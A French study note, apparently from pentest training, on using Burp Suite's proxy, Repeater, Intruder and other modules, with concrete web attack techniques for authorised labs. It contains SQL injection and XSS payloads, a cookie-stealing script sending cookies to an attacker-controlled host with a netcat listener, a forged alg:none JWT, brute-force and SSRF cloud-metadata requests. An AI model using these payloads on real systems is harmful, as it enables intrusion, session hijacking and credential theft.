# Burp Suite — Notes complètes

> Mes notes de référence sur Burp Suite : interface, modules, workflows d'attaque, et techniques concrètes.  

---

## Table des matières

1. [C'est quoi Burp Suite exactement ?](#1-cest-quoi-burp-suite-exactement-)
2. [Installation et configuration initiale](#2-installation-et-configuration-initiale)
3. [Module Proxy — l'intercepteur](#3-module-proxy--lintercepteur)
4. [Module Repeater — rejouer et tester](#4-module-repeater--rejouer-et-tester)
5. [Module Intruder — automatiser les attaques](#5-module-intruder--automatiser-les-attaques)
6. [Module Decoder — encoder et décoder](#6-module-decoder--encoder-et-décoder)
7. [Module Scanner — détection automatique](#7-module-scanner--détection-automatique)
8. [Module Comparer](#8-module-comparer)
9. [Techniques d'attaque concrètes](#9-techniques-dattaque-concrètes)
   - [SQL Injection via Burp](#91-sql-injection-via-burp)
   - [XSS via Burp](#92-xss-via-burp)
   - [IDOR via Burp](#93-idor-via-burp)
   - [Manipulation de JWT via Burp](#94-manipulation-de-jwt-via-burp)
   - [Brute force de formulaire via Intruder](#95-brute-force-de-formulaire-via-intruder)
   - [Fuzzing de répertoires via Intruder](#96-fuzzing-de-répertoires-via-intruder)
   - [CSRF via Burp](#97-csrf-via-burp)
   - [SSRF via Burp](#98-ssrf-via-burp)
10. [Lire une requête brute à livre ouvert](#10-lire-une-requête-brute-à-livre-ouvert)
11. [Extensions Burp indispensables](#11-extensions-burp-indispensables)
12. [Workflow type en pentest web](#12-workflow-type-en-pentest-web)
13. [Mémo rapide](#13-mémo-rapide)

---

## 1. C'est quoi Burp Suite exactement ?

Burp Suite est un **proxy HTTP interactif** : il se positionne entre mon navigateur et le serveur cible, et intercepte tout le trafic HTTP/HTTPS qui passe. C'est l'outil central du pentest web, développé par PortSwigger.

L'idée de base est simple : au lieu de laisser le navigateur envoyer directement ses requêtes au serveur, Burp les attrape au vol, me les montre en clair, me laisse les modifier comme je veux, puis les transmet au serveur. La réponse du serveur passe aussi par Burp dans l'autre sens.

```
Navigateur → [Burp intercept] → Serveur
Navigateur ← [Burp intercept] ← Serveur
```

**Pourquoi c'est puissant :**

Toute la "sécurité" frontend (JavaScript de validation, boutons désactivés, champs cachés, limites de longueur dans les formulaires) est contournée automatiquement. Ces protections s'exécutent dans mon navigateur — mais Burp intercepte la requête après elles, avant qu'elle parte vers le serveur. Je peux donc envoyer exactement ce que je veux, peu importe ce que l'interface graphique prétend interdire.

**Les versions :**

* **Community Edition** — gratuite, fonctionnalités limitées (pas de scanner automatique, Intruder bridé)
* **Professional** — payante (~449$/an), scanner actif, Intruder sans limite, Burp Collaborator
* **Enterprise** — pour les équipes, intégration CI/CD

Dans le cadre de ma formation Jedha, je travaille avec la version Community et les labs PortSwigger.

---

## 2. Installation et configuration initiale

### Installer Burp Suite

```bash
# Sur Kali Linux (pré-installé, mais pour mettre à jour)
sudo apt update && sudo apt install burpsuite

# Téléchargement direct PortSwigger
# https://portswigger.net/burp/releases/community/latest
```

### Configurer le proxy dans le navigateur

Burp écoute par défaut sur `127.0.0.1:8080`. Je dois dire à mon navigateur d'envoyer son trafic là.

**Méthode recommandée — FoxyProxy (extension Firefox/Chrome) :**

```
1. Installer l'extension FoxyProxy
2. Créer un nouveau proxy : 127.0.0.1 port 8080
3. Activer/désactiver en un clic selon que je veux intercepter ou pas
```

**Méthode manuelle Firefox :**
```
Préférences → Réseau → Paramètres de connexion
→ Configuration manuelle du proxy
→ HTTP : 127.0.0.1  Port : 8080
→ Cocher "Utiliser ce proxy pour HTTPS également"
```

### Installer le certificat CA de Burp (indispensable pour HTTPS)

Sans ce certificat, mon navigateur refusera les connexions HTTPS interceptées par Burp (alerte de sécurité).

```
1. Avec Burp ouvert et le proxy configuré dans Firefox
2. Naviguer vers : http://burpsuite (ou http://burp)
3. Cliquer "CA Certificate" → télécharger cacert.der
4. Firefox → Préférences → Confidentialité → Certificats → Importer
5. Cocher "Faire confiance à ce CA pour identifier les sites web"
```

Une fois fait, Burp peut déchiffrer tout mon trafic HTTPS sans alertes. Il se positionne comme un proxy de confiance entre moi et le serveur — il maintient sa propre connexion TLS vers le vrai serveur d'un côté, et une autre connexion TLS avec mon navigateur de l'autre.

### Vérifier que ça marche

```
1. Dans Burp → Proxy → Intercept → "Intercept is on"
2. Dans Firefox → naviguer vers http://example.com
3. La requête doit apparaître dans Burp, en attente
4. Cliquer "Forward" pour la laisser passer
```

---

## 3. Module Proxy — l'intercepteur

C'est le cœur de Burp. Tout passe par là.

### L'onglet Intercept

```
Burp Suite → Proxy → Intercept
```

Quand "Intercept is on", chaque requête HTTP que mon navigateur envoie est capturée et mise en pause ici. Je la vois en clair, je peux la modifier, puis je choisis quoi faire :

* **Forward** — envoyer la requête telle quelle (ou modifiée) au serveur
* **Drop** — abandonner la requête (le serveur ne la reçoit jamais)
* **Action** — envoyer vers Repeater, Intruder, Scanner, etc.
* **Intercept is off** — désactiver l'interception (les requêtes passent sans être bloquées)

**Une requête interceptée ressemble à ça :**

```http
POST /login HTTP/1.1
Host: target.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 30
Cookie: session=a3f9b2c1e8d7

username=admin&password=1234
```

Je peux modifier n'importe quel champ directement dans l'éditeur. Changer `password=1234` en `password=' OR '1'='1`, changer un header, ajouter un cookie — tout est éditable.

### L'onglet HTTP History

```
Burp Suite → Proxy → HTTP History
```

C'est le journal de tout le trafic HTTP qui a transité par Burp, même quand l'intercept est off. Indispensable pour :

* Retrouver une requête que j'ai laissé passer sans l'intercepter
* Analyser tous les endpoints que mon navigateur a contactés
* Identifier des paramètres intéressants à tester

**Ce que j'y cherche en priorité :**

```
→ Requêtes POST (formulaires, APIs — souvent les plus intéressantes)
→ Paramètres dans l'URL (?id=, ?user=, ?file=)
→ Headers Authorization (Bearer tokens, Basic auth)
→ Cookies de session
→ Réponses avec des codes 302 (redirections après login)
→ Réponses 500 (quelque chose a planté côté serveur)
```

**Filtres utiles dans HTTP History :**

```
Filter bar → Show only : 
  - Parameterized requests (uniquement les requêtes avec paramètres)
  - In-scope items (uniquement les URLs dans mon scope défini)
```

### Définir le Scope

Le scope évite de polluer mon historique avec du trafic hors-cible (publicités, analytics Google, CDN).

```
Burp Suite → Target → Scope → Add
→ Include in scope : https://target.com/*
→ Cocher "Use advanced scope control" pour plus de précision
```

Une fois le scope défini, dans HTTP History je filtre sur "Show only in-scope items" — je ne vois plus que le trafic de ma cible.

### L'onglet WebSockets History

Pour les applications qui utilisent WebSockets (connexions persistantes bidirectionnelles, courant dans les apps modernes). Burp intercepte et journalise aussi ces échanges.

---

## 4. Module Repeater — rejouer et tester

```
Burp Suite → Repeater
```

Le Repeater est mon outil de test manuel. Je lui envoie une requête depuis Proxy ou HTTP History (clic droit → "Send to Repeater"), et je peux la rejouer autant de fois que je veux en la modifiant à chaque fois — sans avoir à repasser par le navigateur.

**Workflow type :**

```
1. J'intercepte une requête dans Proxy
2. Clic droit → "Send to Repeater"
3. Dans Repeater, je modifie un paramètre
4. Je clique "Send"
5. Je vois la réponse du serveur à droite
6. Je modifie encore, je renvoie
7. Je compare les réponses pour détecter des comportements anormaux
```

**Exemple — tester une injection SQL manuellement :**

```http
# Requête originale
GET /user?id=1 HTTP/1.1
Host: target.com

# Test 1 — apostrophe simple pour provoquer une erreur SQL
GET /user?id=1' HTTP/1.1

# Test 2 — toujours vrai (pour récupérer tous les enregistrements)
GET /user?id=1 OR 1=1-- HTTP/1.1

# Test 3 — blind SQLi par temporisation
GET /user?id=1 AND SLEEP(5)-- HTTP/1.1
```

Je compare les réponses :
* Réponse identique à l'original → probablement pas vulnérable
* Erreur SQL dans la réponse → vulnérable (et le message d'erreur me donne des infos sur le SGBD)
* Réponse avec plus de données → injection fonctionnelle
* Délai de 5 secondes sur le SLEEP → blind SQLi confirmée

**Raccourcis clavier utiles dans Repeater :**

```
Ctrl+R    → Send (envoyer la requête)
Ctrl+Z    → Annuler la dernière modification
Ctrl+A    → Sélectionner tout
```

**L'onglet de comparaison :**

Dans Repeater, chaque requête envoyée est conservée dans un historique (flèches gauche/droite en haut). Je peux naviguer entre les tentatives pour comparer les réponses.

---

## 5. Module Intruder — automatiser les attaques

```
Burp Suite → Intruder
```

L'Intruder automatise les requêtes répétitives — brute force, fuzzing, tests de paramètres multiples. Je lui donne une requête, je lui indique où injecter (les positions), je lui donne une liste de valeurs (le payload), et il envoie tout ça automatiquement.

**Note importante :** En version Community, l'Intruder est fortement bridé (délai artificiel de 1 seconde entre les requêtes). Pour du fuzzing rapide, je préfère `ffuf` ou `wfuzz` en ligne de commande.

### Les 4 types d'attaque

**Sniper (le plus courant)**  
Un seul jeu de payload. Burp teste chaque valeur sur une position à la fois (si j'ai plusieurs positions, il les teste l'une après l'autre, pas simultanément).

```
Requête : POST /login
Body : username=§admin§&password=§password§

Avec Sniper et payload ["admin","root","pierre"] :
→ Tentative 1 : username=admin&password=password (position 1 = admin)
→ Tentative 2 : username=root&password=password  (position 1 = root)
→ Tentative 3 : username=pierre&password=password
→ Tentative 4 : username=admin&password=admin    (position 2 = admin)
...
```

**Battering Ram**  
Un seul jeu de payload, mais la même valeur est injectée dans toutes les positions simultanément.

```
Tentative 1 : username=admin&password=admin
Tentative 2 : username=root&password=root
```

**Pitchfork**  
Plusieurs jeux de payloads (un par position), utilisés en parallèle ligne par ligne.

```
Payload 1 (usernames) : admin, root, pierre
Payload 2 (passwords) : password123, toor, azerty

→ Tentative 1 : username=admin&password=password123
→ Tentative 2 : username=root&password=toor
→ Tentative 3 : username=pierre&password=azerty
```

Utile pour tester des paires credential connues (credential stuffing).

**Cluster Bomb**  
Plusieurs jeux de payloads, toutes les combinaisons possibles (produit cartésien).

```
Payload 1 : [admin, root]
Payload 2 : [password, 1234, azerty]

→ 6 tentatives : admin/password, admin/1234, admin/azerty, root/password, root/1234, root/azerty
```

### Configurer une attaque Intruder

```
1. Intercepter une requête dans Proxy
2. Clic droit → "Send to Intruder"
3. Onglet "Positions" :
   - Cliquer "Clear §" pour effacer les positions par défaut
   - Sélectionner la valeur à fuzzer
   - Cliquer "Add §" (ou Ctrl+I)
   - La valeur est maintenant entourée de §valeur§
4. Onglet "Payloads" :
   - Payload type : Simple list / Runtime file / Numbers / etc.
   - Payload Options : coller ma liste ou charger un fichier
5. "Start Attack"
```

### Analyser les résultats

Je trie les résultats par :
* **Status** — un 200 là où j'attendais des 401 = bingo
* **Length** — une réponse plus longue que les autres = contenu différent retourné
* **Time** — une réponse plus lente = potentiel blind SQLi avec SLEEP

---

## 6. Module Decoder — encoder et décoder

```
Burp Suite → Decoder
```

Le Decoder me permet de transformer des données dans tous les formats d'encodage courants, sans quitter Burp.

### Encodages disponibles

| Encodage | Usage typique |
|---|---|
| URL encode | Paramètres dans les URLs (`%20` = espace) |
| HTML encode | Contenu HTML (`&lt;` = `<`) |
| Base64 | JWT, headers Authorization Basic, cookies |
| Base64 URL-safe | JWT spécifiquement (remplace `+` par `-` et `/` par `_`) |
| Hex | Représentation hexadécimale |
| Gzip | Décompression |
| ASCII Hex | Conversion ASCII ↔ hexadécimal |

### Utilisation pratique

```
1. Je copie une valeur depuis HTTP History (ex: un cookie, un token JWT)
2. Je la colle dans Decoder
3. Je sélectionne "Decode as Base64" pour voir ce que c'est
4. Je modifie la valeur décodée
5. Je sélectionne "Encode as Base64" pour re-encoder
6. Je copie le résultat et je le recolle dans Repeater ou Proxy
```

**Exemple — décoder un JWT manuellement dans Decoder :**

```
JWT complet :
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InBpZXJyZSIsInJvbGUiOiJ1c2VyIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c

Je découpe sur les points et je décode chaque partie en Base64 URL-safe :

Header (partie 1) :
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9
→ {"alg":"HS256","typ":"JWT"}

Payload (partie 2) :
eyJ1c2VybmFtZSI6InBpZXJyZSIsInJvbGUiOiJ1c2VyIn0
→ {"username":"pierre","role":"user"}

Signature (partie 3) :
SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
→ signature HMAC-SHA256 (ne peut pas être décodée sans la clé secrète)
```

### Chaîner les encodages

Decoder peut chaîner plusieurs opérations. Par exemple pour de l'URL encoding double :

```
Valeur originale : <script>alert(1)</script>
→ URL encode une fois : %3Cscript%3Ealert%281%29%3C%2Fscript%3E
→ URL encode deux fois : %253Cscript%253Ealert%25281%2529%253C%252Fscript%253E
```

Utile pour contourner des filtres qui ne font qu'un seul niveau de décodage.

---

## 7. Module Scanner — détection automatique

```
Burp Suite → Scanner  (Pro uniquement en actif, passif disponible en Community)
```

### Scanner passif (disponible en Community)

Le scanner passif analyse silencieusement tout le trafic qui passe par Burp sans envoyer de requêtes supplémentaires. Il remonte des alertes sur :

* Informations sensibles exposées (clés API, mots de passe en clair dans les réponses)
* Headers de sécurité manquants (CSP, X-Frame-Options, HSTS)
* Cookies sans flag HttpOnly ou Secure
* Formulaires sans protection CSRF
* Versions de logiciels exposées dans les headers

```
Burp Suite → Dashboard → Issue activity
→ Toutes les alertes du scanner passif apparaissent ici
```

### Scanner actif (Pro seulement)

Lance des tests automatiques sur les endpoints — il envoie des payloads spécifiques pour détecter :

* SQL Injection
* XSS (réfléchi, stocké, DOM-based)
* Command Injection
* Path Traversal
* XXE (XML External Entity)
* SSRF

```
Clic droit sur une requête dans HTTP History
→ "Scan" → "Active Scan"
→ Configurer les options de scan
→ Lancer
```

**Important :** le scanner actif envoie du vrai trafic malveillant vers la cible. Je ne l'utilise que sur des environnements où j'ai l'autorisation explicite (CTF, labs, bug bounty avec scope défini, test interne autorisé). Jamais sur un site en production sans accord écrit.

---

## 8. Module Comparer

```
Burp Suite → Comparer
```

Permet de comparer deux requêtes ou deux réponses côte à côte pour identifier les différences. Utile pour :

* Comparer la réponse d'un login réussi vs un login échoué
* Identifier ce qui change dans une réponse quand je modifie un paramètre
* Détecter des différences subtiles dans du blind SQLi

```
1. Clic droit sur une réponse dans Repeater → "Send to Comparer"
2. Faire la même chose avec une autre réponse
3. Dans Comparer → "Compare responses"
4. Les différences sont surlignées
```

---

## 9. Techniques d'attaque concrètes

### 9.1 SQL Injection via Burp

**Détection :**

```
1. J'intercepte une requête avec un paramètre (GET ou POST)
2. J'envoie vers Repeater
3. Je teste avec une apostrophe simple dans le paramètre :
```

```http
# Requête originale
GET /product?id=1 HTTP/1.1
Host: target.com

# Test d'injection
GET /product?id=1' HTTP/1.1
```

**Réponses révélatrices :**

```
→ Erreur SQL visible dans la réponse :
  "You have an error in your SQL syntax near ''1'' at line 1"
  "Unclosed quotation mark after the character string"
  → SQLi confirmée, et je connais le SGBD (MySQL, MSSQL, etc.)

→ Réponse vide ou différente sans erreur :
  → Possible blind SQLi

→ Réponse identique à l'original :
  → Soit pas vulnérable, soit les erreurs sont masquées
```

**Extraire des données (UNION-based SQLi) :**

```http
# Trouver le nombre de colonnes retournées
GET /product?id=1 ORDER BY 1-- HTTP/1.1
GET /product?id=1 ORDER BY 2-- HTTP/1.1
GET /product?id=1 ORDER BY 3-- HTTP/1.1
# Quand ça plante → je connais le nombre de colonnes

# Identifier quelle colonne est affichée
GET /product?id=0 UNION SELECT NULL,NULL,NULL-- HTTP/1.1
GET /product?id=0 UNION SELECT 'a',NULL,NULL-- HTTP/1.1
# Quand le 'a' apparaît dans la réponse → je sais quelle colonne est affichée

# Extraire les données
GET /product?id=0 UNION SELECT username,password,NULL FROM users-- HTTP/1.1
```

**Blind SQLi par temporisation :**

```http
# MySQL
GET /product?id=1 AND SLEEP(5)-- HTTP/1.1
# Si la réponse prend 5 secondes → MySQL vulnérable

# PostgreSQL
GET /product?id=1; SELECT pg_sleep(5)-- HTTP/1.1

# MSSQL
GET /product?id=1; WAITFOR DELAY '0:0:5'-- HTTP/1.1
```

**Automatiser avec SQLmap après confirmation manuelle :**

```bash
# Extraire la requête depuis Burp : clic droit → "Save item" → fichier .txt
sqlmap -r request.txt --dbs                    # lister les bases de données
sqlmap -r request.txt -D target_db --tables    # lister les tables
sqlmap -r request.txt -D target_db -T users --dump  # extraire la table users
```

---

### 9.2 XSS via Burp

**Détection de XSS réfléchi :**

```http
# Je cherche un paramètre dont la valeur est réfléchie dans la réponse HTML
GET /search?q=test HTTP/1.1

# Dans la réponse :
<p>Résultats pour : test</p>
# → ma valeur "test" est insérée dans le HTML → potentiellement injectable

# Je teste avec une balise basique
GET /search?q=<script>alert(1)</script> HTTP/1.1

# Si la réponse contient le script non filtré :
<p>Résultats pour : <script>alert(1)</script></p>
# → XSS confirmé
```

**Contourner les filtres basiques :**

```
# Si <script> est filtré :
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe src=javascript:alert(1)>

# Si alert est filtré :
<script>confirm(1)</script>
<script>prompt(1)</script>

# Si les guillemets sont filtrés (encodage URL) :
<img src=x onerror=alert`1`>

# Double encodage URL pour contourner un filtre qui décode une seule fois :
%3Cscript%3Ealert(1)%3C/script%3E
```

**Payload vol de cookie (impact réel) :**

```javascript
// Je remplace alert(1) par :
<script>document.location='http://mon-serveur.com/steal?c='+document.cookie</script>

// Sur mon serveur (netcat ou serveur HTTP simple) :
nc -lvnp 80
// → je reçois le cookie de session de la victime quand elle visite la page
```

---

### 9.3 IDOR via Burp

L'IDOR (Insecure Direct Object Reference) c'est quand l'application utilise des identifiants prévisibles pour accéder à des ressources, sans vérifier que l'utilisateur connecté est bien le propriétaire.

**Détection :**

```http
# Je suis connecté avec mon compte et j'accède à mon profil
GET /api/user/1042 HTTP/1.1
Host: target.com
Cookie: session=mon_session_id

# Réponse :
{"id":1042,"username":"pierre","email":"pierre@mail.com","role":"user"}

# Je teste avec un ID différent
GET /api/user/1041 HTTP/1.1

# Si la réponse retourne les données d'un autre utilisateur → IDOR confirmé
{"id":1041,"username":"marie","email":"marie@mail.com","role":"admin"}
```

**Automatiser la découverte avec Intruder :**

```
1. J'envoie la requête vers Intruder
2. Je mets le paramètre ID en position : /api/user/§1042§
3. Payload type : Numbers
4. Range : 1 à 2000 (par exemple)
5. Je lance l'attaque
6. Je trie par Length → les réponses plus longues = données retournées
```

**IDOR sur d'autres types de paramètres :**

```http
# Paramètre dans le body d'une requête POST
POST /api/download HTTP/1.1
{"file_id": "10042"}
→ Je teste "file_id": "10041", "10040", etc.

# Paramètre dans un header
X-User-Id: 1042
→ Je change la valeur

# ID encodé en Base64
# Je décode → je modifie → je ré-encode → je remets dans la requête
```

---

### 9.4 Manipulation de JWT via Burp

**Localiser le JWT :**

```http
# Dans le header Authorization :
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InBpZXJyZSIsInJvbGUiOiJ1c2VyIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c

# Ou dans un cookie :
Cookie: token=eyJhbGciOiJIUzI1...
```

**Décoder manuellement dans Decoder :**

```
Partie 2 (payload) décodée en Base64 URL-safe :
{"username":"pierre","role":"user","iat":1716556800}

→ Je modifie "role":"user" en "role":"admin"
→ Je ré-encode en Base64 URL-safe
→ Je remplace la partie 2 dans le JWT
→ La signature (partie 3) est maintenant invalide
```

**Attaque "alg: none" — tenter de bypasser la vérification de signature :**

```
Nouveau header encodé :
{"alg":"none","typ":"JWT"}
→ En Base64 URL-safe : eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0

Payload modifié encodé :
{"username":"pierre","role":"admin"}
→ En Base64 URL-safe : eyJ1c2VybmFtZSI6InBpZXJyZSIsInJvbGUiOiJhZG1pbiJ9

JWT forgé (signature supprimée, juste un point final) :
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InBpZXJyZSIsInJvbGUiOiJhZG1pbiJ9.

→ Si le serveur accepte alg:none → je suis admin
```

**Avec l'extension JWT Editor (recommandée) :**

L'extension JWT Editor dans Burp (disponible en Community via BApp Store) ajoute un onglet JWT dans Repeater. Elle décode automatiquement, me laisse modifier le payload en JSON, et peut tenter les attaques connues (none, RS256→HS256, key confusion) en un clic.

---

### 9.5 Brute force de formulaire via Intruder

**Scénario : brute force d'un formulaire de login**

```http
# Requête interceptée
POST /login HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

username=admin&password=test
```

```
1. Send to Intruder
2. Positions : je mets le mot de passe en position
   username=admin&password=§test§
3. Attack type : Sniper
4. Payloads : Simple list → je charge rockyou.txt (ou une liste personnalisée)
5. Options → Grep - Match : je cherche un texte qui indique l'échec ("Invalid","Incorrect","Wrong")
   → Quand ce texte est absent de la réponse = login réussi
6. Start Attack
7. Je trie : colonne "Invalid" décochée = le login a fonctionné
```

**Contourner un CSRF token sur le formulaire de login :**

Si le formulaire inclut un token CSRF qui change à chaque requête, j'ai besoin de le récupérer avant chaque tentative de login.

```
Options → Grep - Extract :
→ Extraire le token CSRF de la réponse GET /login
→ Réutiliser cette valeur dans la requête POST suivante

Attack type : Pitchfork avec macro pour ré-extraire le token à chaque round
```

---

### 9.6 Fuzzing de répertoires via Intruder

Je cherche des chemins cachés sur l'application — pages d'admin, endpoints d'API non documentés, fichiers de configuration exposés.

```http
# Requête de base
GET /§test§ HTTP/1.1
Host: target.com
```

```
1. Intruder → Positions : GET /§FUZZ§ HTTP/1.1
2. Payloads : charger une wordlist (ex: /usr/share/wordlists/dirb/common.txt)
3. Start Attack
4. Filtrer par Status Code :
   200 → page existe
   301/302 → redirection vers quelque chose d'existant
   403 → existe mais accès refusé (à tester plus en détail)
   404 → n'existe pas
```

**Wordlists utiles :**

```
/usr/share/wordlists/dirb/common.txt          → répertoires courants
/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt  → plus complet
/usr/share/seclists/Discovery/Web-Content/raft-large-files.txt  → fichiers
```

**Alternative en ligne de commande (plus rapide que Intruder Community) :**

```bash
# ffuf — fuzzing HTTP ultra-rapide
ffuf -u https://target.com/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403

# gobuster
gobuster dir -u https://target.com -w /usr/share/wordlists/dirb/common.txt -s 200,301,302,403
```

---

### 9.7 CSRF via Burp

**Détecter l'absence de protection CSRF :**

```http
# J'intercepte une requête POST sensible (changement de mot de passe, virement, etc.)
POST /account/change-password HTTP/1.1
Host: target.com
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

new_password=test123&confirm_password=test123

# Pas de token CSRF dans la requête → potentiellement vulnérable
```

**Tester si la requête peut être émise cross-origin :**

```
Dans Burp → clic droit sur la requête → "Engagement tools" → "Generate CSRF PoC"
→ Burp génère automatiquement un formulaire HTML qui reproduit la requête
→ Je modifie la valeur (ex: je change le mot de passe vers une valeur que je contrôle)
→ Si la victime visite ma page piège pendant sa session → l'action s'exécute
```

**Ce que génère Burp (exemple) :**

```html
<html>
  <body>
    <form action="https://target.com/account/change-password" method="POST">
      <input type="hidden" name="new_password" value="hacked123">
      <input type="hidden" name="confirm_password" value="hacked123">
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```

---

### 9.8 SSRF via Burp

**Détecter un paramètre qui fait une requête côté serveur :**

```http
# Requête avec un paramètre URL (le serveur va chercher cette URL lui-même)
POST /api/fetch HTTP/1.1
Host: target.com

{"url": "https://example.com/image.jpg"}

# Je remplace l'URL par une adresse interne :
{"url": "http://127.0.0.1/"}
{"url": "http://localhost:8080/admin"}
{"url": "http://192.168.1.1/"}

# Ou par les métadonnées cloud (AWS) :
{"url": "http://169.254.169.254/latest/meta-data/"}
{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
```

**Utiliser Burp Collaborator pour détecter des SSRF out-of-band (Pro) :**

```
Burp → Burp Collaborator client → "Copy to clipboard"
→ J'obtiens une URL unique type : xyz.burpcollaborator.net
→ Je l'injecte dans le paramètre vulnérable
→ Si le serveur fait une requête vers cette URL → j'en suis notifié dans Collaborator
→ SSRF confirmé même si je ne vois rien dans la réponse HTTP
```

**Alternative gratuite pour Collaborator : interactsh ou webhook.site**

```bash
# Démarrer un serveur interactsh
interactsh-client
# → obtenir une URL type : xyz.interact.sh
# → l'utiliser dans le paramètre SSRF
# → les interactions entrantes sont affichées en temps réel
```

---

## 10. Lire une requête brute à livre ouvert

C'est une compétence que je dois avoir automatiquement. Voici comment je lis une requête complète en quelques secondes.

**Exemple de requête brute complexe :**

```http
PUT /api/v2/users/profile HTTP/1.1
Host: app.target.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0
Accept: application/json
Content-Type: application/json
Content-Length: 127
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoxMDQyLCJyb2xlIjoidXNlciJ9.abc123
Cookie: _ga=GA1.2.1234567890; session_id=a3f9b2c1e8d7; csrf_token=xK9mP2

{"username":"pierre","email":"pierre@mail.com","bio":"Hello world","avatar_url":"https://cdn.target.com/avatars/1042.jpg"}
```

**Ma lecture ligne par ligne :**

```
Ligne 1 : PUT /api/v2/users/profile HTTP/1.1
→ Méthode PUT → modification d'une ressource existante
→ Endpoint /api/v2/users/profile → API REST, version 2
→ HTTP/1.1

Host: app.target.com
→ L'application cible est sur un sous-domaine "app" (distinct de www.target.com)
→ Potentiellement d'autres sous-domaines à explorer (admin.target.com ?)

Authorization: Bearer eyJ...
→ JWT présent → à extraire et décoder dans Decoder
→ Voir si je peux modifier le payload (role, user_id)

Cookie: session_id=a3f9b2c1e8d7; csrf_token=xK9mP2
→ session_id = cookie de session → à protéger / à tester
→ csrf_token présent dans le cookie → mais est-il vérifié dans la requête ?
→ Je ne le vois pas dans le body ni dans les headers → peut-être qu'il n'est pas validé

Content-Type: application/json
→ Le body est du JSON → mes injections doivent respecter la syntaxe JSON

Body :
→ "avatar_url" pointe vers une URL externe → potentiel vecteur SSRF
→ Je remplace : "avatar_url": "http://169.254.169.254/latest/meta-data/"
→ "email" : tester une injection SQL dans ce champ
→ "bio" : tester XSS stocké
→ Pas de champ "id" dans le body → l'ID vient probablement du JWT (user_id:1042)
→ Si je modifie user_id dans le JWT et que la signature n'est pas vérifiée → IDOR via JWT
```

---

## 11. Extensions Burp indispensables

Les extensions s'installent via le BApp Store intégré (Burp → Extender → BApp Store).

| Extension | Utilité |
|---|---|
| **JWT Editor** | Décoder, modifier, et attaquer les JWT directement dans Repeater |
| **Autorize** | Tester automatiquement les IDOR — rejoue les requêtes avec un autre token et compare |
| **ActiveScan++** | Améliore le scanner actif avec des détections supplémentaires |
| **Param Miner** | Découvre des paramètres cachés dans les requêtes (headers, cookies, GET params) |
| **Turbo Intruder** | Intruder ultra-rapide basé sur Python — contourne le bridage de la version Community |
| **Logger++** | Journalisation avancée de tout le trafic avec filtres puissants |
| **Upload Scanner** | Teste les vulnérabilités d'upload de fichiers |
| **Hackvertor** | Encodage/décodage avancé directement dans les requêtes |
| **CSRF Scanner** | Détecte automatiquement les endpoints sans protection CSRF |
| **Retire.js** | Détecte les librairies JavaScript obsolètes et vulnérables |

**Installation :**

```
Burp Suite → Extender → BApp Store → chercher l'extension → Install
```

Certaines extensions nécessitent Jython (Python 2 pour Burp). Si demandé :

```
Burp → Extender → Options → Python Environment → sélectionner jython-standalone.jar
```

---

## 12. Workflow type en pentest web

Voici la séquence que j'applique sur un lab ou une cible autorisée.

### Phase 1 — Reconnaissance passive avec Burp

```
1. Ouvrir Burp, activer le proxy dans Firefox
2. Intercept OFF (je veux juste naviguer et enregistrer)
3. Naviguer sur toute l'application : toutes les pages, tous les formulaires,
   me connecter avec un compte de test, explorer les fonctionnalités
4. Burp → Target → Site Map → je vois l'arborescence complète de l'app
5. Burp → Target → Scope → définir le scope sur le domaine cible
```

### Phase 2 — Analyse de la surface d'attaque

```
Burp → Proxy → HTTP History → filtrer "In-scope only" + "Parameterized requests"

Je cherche :
→ Requêtes POST avec des données sensibles
→ Paramètres qui ressemblent à des IDs (id=, user_id=, file=, etc.)
→ Headers Authorization (JWT, Basic auth)
→ Endpoints d'API (/api/, /v1/, /v2/)
→ Fonctionnalités d'upload de fichiers
→ Champs de texte libre (bio, commentaire, recherche) → XSS potentiel
→ Paramètres qui contiennent des URLs → SSRF potentiel
→ Réponses 500 déjà présentes → quelque chose plante déjà
```

### Phase 3 — Tests manuels dans Repeater

```
Pour chaque endpoint intéressant :
1. Send to Repeater
2. Tester les injections de base :
   → Apostrophe simple ' → SQLi ?
   → <script>alert(1)</script> → XSS ?
   → ../../../etc/passwd → Path Traversal ?
   → SLEEP(5) → Blind SQLi ?
   → {{7*7}} → Template Injection ?
3. Analyser les réponses (status code, longueur, contenu, temps)
4. Itérer sur ce qui réagit de manière inhabituelle
```

### Phase 4 — Tests automatisés ciblés avec Intruder

```
Pour les endpoints qui réagissent :
→ Brute force si login form
→ Fuzzing d'IDs si IDOR suspect
→ Fuzzing de chemins si répertoires cachés recherchés
→ Fuzzing de paramètres si Param Miner a détecté des params cachés
```

### Phase 5 — Documentation

```
Pour chaque vulnérabilité trouvée :
→ Sauvegarder la requête (clic droit → Save item)
→ Faire une capture d'écran de la réponse
→ Noter le payload exact qui a fonctionné
→ Classifier la sévérité (critique/haute/moyenne/faible)
→ Documenter la preuve d'impact (ex: données extraites, compte admin accessible)
```

---

## 13. Mémo rapide

```
Raccourcis clavier essentiels :

Ctrl+R    → Send to Repeater (depuis Proxy ou HTTP History)
Ctrl+I    → Send to Intruder
Ctrl+S    → Send to Scanner (Pro)
Ctrl+D    → Send to Decoder
Ctrl+Shift+R → Envoyer la requête dans Repeater

Dans Repeater :
